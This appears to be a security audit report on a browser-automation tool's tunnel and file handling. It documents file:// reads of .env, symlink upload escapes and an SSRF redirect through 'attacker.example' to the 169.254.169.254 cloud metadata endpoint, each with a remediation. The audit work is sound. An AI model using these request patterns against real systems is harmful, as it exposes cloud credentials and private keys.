# gstack injection / SSRF / path-traversal review (2026-12-05)

Scope: command injection, SSRF, path traversal, unsafe deserialization, template
injection. Priority surfaces: `browse/src/` (URL/path/eval/CDP), `bin/`,
pair-agent tunnel dispatch, `lib/` process spawn, `setup`, `supabase/functions`,
`ios-qa/daemon`, `scripts/`.

Trust model applied: same-user local CLI abuse of their own files is **not** a
finding unless a remote or lower-privileged attacker (ngrok tunnel token, prompt
injection, malicious repo content) can reach the sink.

---

## Validated findings (MEDIUM+)

### 1. HIGH — Tunnel `file://` reads project/temp files (bypasses TEMP-only /file policy)

**Location:** `browse/src/url-validation.ts` (`file:` branch + `validateReadPath`);
`browse/src/server.ts` (`TUNNEL_COMMANDS`, `TUNNEL_PATHS`, `GET /file`);
default `/pair` scopes omit `domains`.

**Title:** Remote pair-agent can exfiltrate cwd/TEMP_DIR via `file://` + `text`/`html`

**Description:**
`GET /file` is deliberately **not** on the tunnel allowlist and
`validateTempPath` restricts remote file serving to `TEMP_DIR` only — comments
call out preventing project-file exfil. But tunnel `goto`/`newtab` still accept
`file://` URLs under `SAFE_DIRECTORIES` (`TEMP_DIR` **and** `process.cwd()`).
Default pairing does not set `domains`, so `checkDomain` is a no-op. A remote
session can `goto file:///<cwd>/.env` (or any readable file under the repo /
`/tmp`) and read the body with tunnel-allowed `text` / `html` / `snapshot`.

**Impact:**
Internet-facing pair-agent sessions (stolen/leaked setup key or malicious remote
agent) can read secrets and source from the project tree and temp dir, defeating
the TEMP-only remote file policy.

**Attack path:**
1. User runs `/pair-agent` with ngrok; setup key / tunnel URL leaks or remote is hostile.
2. `POST /connect` → session token (default scopes, no domain list).
3. `goto` `file:///<absolute-path-under-cwd>/.env` (passes `validateReadPath`).
4. `text` or `html` returns file contents over the tunnel.

**Evidence:**
- ```242:269:browse/src/url-validation.ts``` — `file:` allowed after `validateReadPath`
- ```15:16:browse/src/path-security.ts``` — SAFE_DIRECTORIES = TEMP + cwd; TEMP_ONLY for `/file`
- ```290:323:browse/src/server.ts``` — tunnel paths = `/connect`,`/command`; commands include `goto`,`text`,`html`
- ```2696:2716:browse/src/server.ts``` — `/file` uses `validateTempPath` (not on tunnel)
- ```2375:2385:browse/src/server.ts``` — default pair scopes; `domains` optional

**Remediation:**
- On `surface === 'tunnel'`, reject `file:` in `validateNavigationUrl` (or force
  TEMP_ONLY realpath checks).
- Or require explicit `--domain` / deny-by-default domains for pair tokens and
  treat `file:` as disallowed unless allowlisted.

---

### 2. HIGH — Cloud-metadata SSRF bypass via redirects / post-goto navigations

**Location:** `browse/src/url-validation.ts` (`validateNavigationUrl`); sinks in
`browse/src/write-commands.ts` (`goto`, `download`, `scrape`),
`browse/src/browser-manager.ts` (`newTab`), tunnel allowlist in
`browse/src/server.ts` (`TUNNEL_COMMANDS` includes `goto`, `newtab`, `wait`,
`html`, `text`, `snapshot`).

**Title:** Metadata blocklist applies only to the first navigation URL

**Description:**
`validateNavigationUrl` blocks literal and DNS-resolved cloud metadata hosts
(`169.254.169.254`, GCP/Azure metadata names, ULA/link-local IPv6). That check
runs **only** on the URL passed to `goto` / `newtab` / `download` /
`scrape`. Playwright/Chromium then follow HTTP redirects and allow the page to
navigate further (meta refresh, JS `location`) with **no re-validation**. There
is no `page.route` / request-abort guard for metadata IPs on subsequent hops.
`framenavigated` only clears refs.

**Impact:**
A caller who can issue `goto` (local agent under prompt injection, or a
pair-agent session over ngrok) can reach IMDSv1 / GCP / Azure metadata and read
the response with `html` / `text` / `snapshot` (all tunnel-allowed). That yields
cloud instance credentials / identity tokens — beyond intended browser QA.

**Attack path:**
1. Enable pair-agent + ngrok (or abuse a local browse agent via prompt injection).
2. Obtain a scoped session token (default scopes include `read`+`write`+`admin`).
3. `POST /command` `{ "command": "goto", "args": ["https://attacker.example/imds"] }`
   where `/imds` returns `302 Location: http://169.254.169.254/latest/meta-data/`.
   Direct `goto http://169.254.169.254/...` is blocked; the redirect is not.
4. Optionally `wait` then `html` / `text` to exfiltrate the metadata body.
5. Alternate: first hop serves HTML/`location.href = 'http://169.254.169.254/...'`;
   same read-back.

Same class on local `download` / `scrape`: `page.request.fetch(url)` follows
redirects after a single `validateNavigationUrl(url)` on the first hop
(explicitly documented as the metadata guard at
`write-commands.ts:1269-1277`).

**Evidence:**
- ```228:312:browse/src/url-validation.ts``` — first-hop only validation
- ```144:154:browse/src/write-commands.ts``` — `goto` validates then
  `page.goto(normalizedUrl)` (Playwright follows redirects)
- ```1268:1278:browse/src/write-commands.ts``` — download fetch validates once
- ```313:323:browse/src/server.ts``` — tunnel allows `goto`, `html`, `text`, `wait`
- ```1872:1881:browse/src/browser-manager.ts``` — `framenavigated` does not
  re-check URL safety

**Remediation:**
- Intercept every main-frame navigation / every `APIRequest` redirect hop; abort
  if the target host is metadata/blocked (reuse `validateNavigationUrl` or a
  sync IP check).
- Prefer `page.route('**/*', ...)` (or CDP `Fetch.enable`) deny-list for
  `169.254.0.0/16`, ULA, and known metadata hostnames for the lifetime of the
  context.
- For `page.request.fetch` / scrape: set `maxRedirects: 0` and manually
  re-validate each `Location`, or use a redirect callback that runs the
  blocklist.
- Consider blocking client-side navigations to link-local after `goto` returns.

---

### 3. MEDIUM — Tunnel disk writes via `screenshot` / `snapshot` paths

**Location:** `browse/src/server.ts` `canDispatchOverTunnel` / `TUNNEL_COMMANDS`;
`browse/src/meta-commands.ts` `screenshot`; `browse/src/snapshot.ts` annotate paths.

**Title:** Tunnel blocks `--out` but still allows path-based screenshot writes

**Description:**
Comments and tunnel error hints say disk write / `--out` is never allowed over
the tunnel. `canDispatchOverTunnel` only rejects invocations with `--out`.
`screenshot` (tunnel-allowed) still accepts a positional output path and writes
PNG under `SAFE_DIRECTORIES` after `validateOutputPath`. Snapshot annotate
flags can likewise write under those dirs.

**Impact:**
Remote pair sessions can create/overwrite files in the project cwd or `/tmp`
(e.g. clobber configs, plant content for later `file://` read). Weaker than
arbitrary path write, but contradicts the stated tunnel capability boundary.

**Attack path:**
1. Paired remote: `screenshot /path/under/cwd/owned.png` (or default `/tmp/...`).
2. File written on the host; combine with finding #1 to round-trip content.

**Evidence:**
- ```332:341:browse/src/server.ts``` — only `--out` gated
- ```313:323:browse/src/server.ts``` — `screenshot` in `TUNNEL_COMMANDS`
- ```440:494:browse/src/meta-commands.ts``` — path arg → `validateOutputPath` → write

**Remediation:**
- On tunnel surface, force `--base64` (or TEMP_DIR-only fixed names) for
  screenshot/snapshot; reject caller-supplied paths.
- Extend `canDispatchOverTunnel` to deny path-bearing write shapes, not just `--out`.

---

### 4. MEDIUM — `upload` skips realpath for relative paths (symlink escape)

**Location:** `browse/src/write-commands.ts` case `upload` (~601–614)

**Title:** Relative upload paths bypass SAFE_DIRECTORIES symlink resolution

**Description:**
Absolute upload paths are `realpathSync`'d and checked against
`SAFE_DIRECTORIES` (`TEMP_DIR`, cwd). Relative paths only reject a normalized
string containing `..`. A relative path that is a symlink to a file outside the
safe dirs (e.g. repo file `fixtures/logo.png` → `../../.env` or
`~/.ssh/id_rsa`) passes the check; `setInputFiles` follows the symlink and
uploads the target bytes.

**Impact:**
Lower-privileged content (malicious dependency / PR adding a symlink, or prompt
injection instructing `upload @ref ./evil-link`) can cause the browse agent to
exfiltrate host secrets into a page-controlled file input. Absolute symlink
escapes are already blocked; this is an inconsistent hole in the same policy.

**Attack path:**
1. Land a symlink under the project tree (or `/tmp`) pointing at a secret file.
2. With write-scoped browse access: `browse upload @fileInput path/to/symlink`.
3. Submit the form / let the page JS read the uploaded content.

Note: `upload` is **not** in `TUNNEL_COMMANDS` (local / non-tunnel only).

**Evidence:**
- ```601:614:browse/src/write-commands.ts``` — `realpathSync` only inside
  `if (path.isAbsolute(fp))`
- Contrast: ```33:75:browse/src/path-security.ts``` — `validateOutputPath`
  always resolves symlinks

**Remediation:**
- Resolve every upload path with `fs.realpathSync(path.resolve(fp))` and require
  `SAFE_DIRECTORIES.some(dir => isPathWithin(real, dir))`, same as absolute
  paths / `validateReadPath`.
- Add a regression test: symlink under cwd → `/etc/passwd` must throw.

---

## Triaged candidates (not MEDIUM+ / failed validation)

| Candidate | Why it failed |
|-----------|----------------|
| `meta-commands.ts` `osascript ... "${appName}"` | `appName` from hardcoded list (`Comet`, `Google Chrome`, …), not attacker input |
| `cookie-import-browser.ts` PowerShell DPAPI | Fixed script string; ciphertext via stdin, argv array |
| `lib/gbrain-exec.ts` `shell: true` + `windowsShellQuote` | Args are local gbrain CLI operands; no remote untrusted sink demonstrated |
| `GET /file` `Content-Disposition` filename interpolation | Path constrained by `validateTempPath`; endpoint **not** in `TUNNEL_PATHS` (local listener only) |
| `cookie-picker-ui.ts` `innerHTML` | User/API strings passed through `escHtml` |
| `ios-qa/daemon` header forward (`x-session-id`, `content-type`) | Node HTTP parser rejects CRLF in header values; values already parsed |
| `supabase/functions/*` | JSON parse + allowlisted fields / truncated strings; no shell/deser gadgets |
| `setup` `eval "$probe_cmd"` | Constant Playwright probe string, not user input |
| `bin/*.sh` title/version rewrite | `NEW_VERSION` digit-validated; titles via `printf`, not `eval` |
| Private-IP / localhost navigation | Explicit product policy for local QA (`url-validation.ts` header comment) |
| Tunnel `eval` | Requires admin (default on pair) + file under SAFE_DIRECTORIES; executes in **page** JS sandbox, not Node; `--out` blocked on tunnel |
| YAML/JSON `JSON.parse` of configs/state | Data-only; no `yaml.load` code execution, no `vm`/`Function` on untrusted input |
| make-pdf / design HTML | Cover/TOC strings `escapeHtml`'d; chapter body is trusted rendered markdown pipeline (local CLI) |
| DNS rebinding TOCTOU alone | Residual risk subsumed by finding #2 (redirect/JS nav already bypasses without rebinding); DNS fail-open is a hardening gap |
| `--domain` bypass via in-page nav | Real when domains are set; same root cause as finding #2; default pair has empty domains so checkDomain is unused until operators pass `--domain` |
| iOS Tailnet WhoIs / bind `127.0.0.1` | Default bind fails closed for remote peers unless Tailscale Serve is configured; not validated as reachable MEDIUM in stock config |

---

## Suggested follow-ups (hardening, not scored)

- Re-validate or deny metadata on every redirect hop for `download`/`scrape` as
  part of fixing finding #2’s navigation interceptor.
- Align `upload` with `validateReadPath` (finding #4).
- Consider dropping `eval` from `TUNNEL_COMMANDS` unless `--admin` was explicit
  (today default pair scopes already include admin).
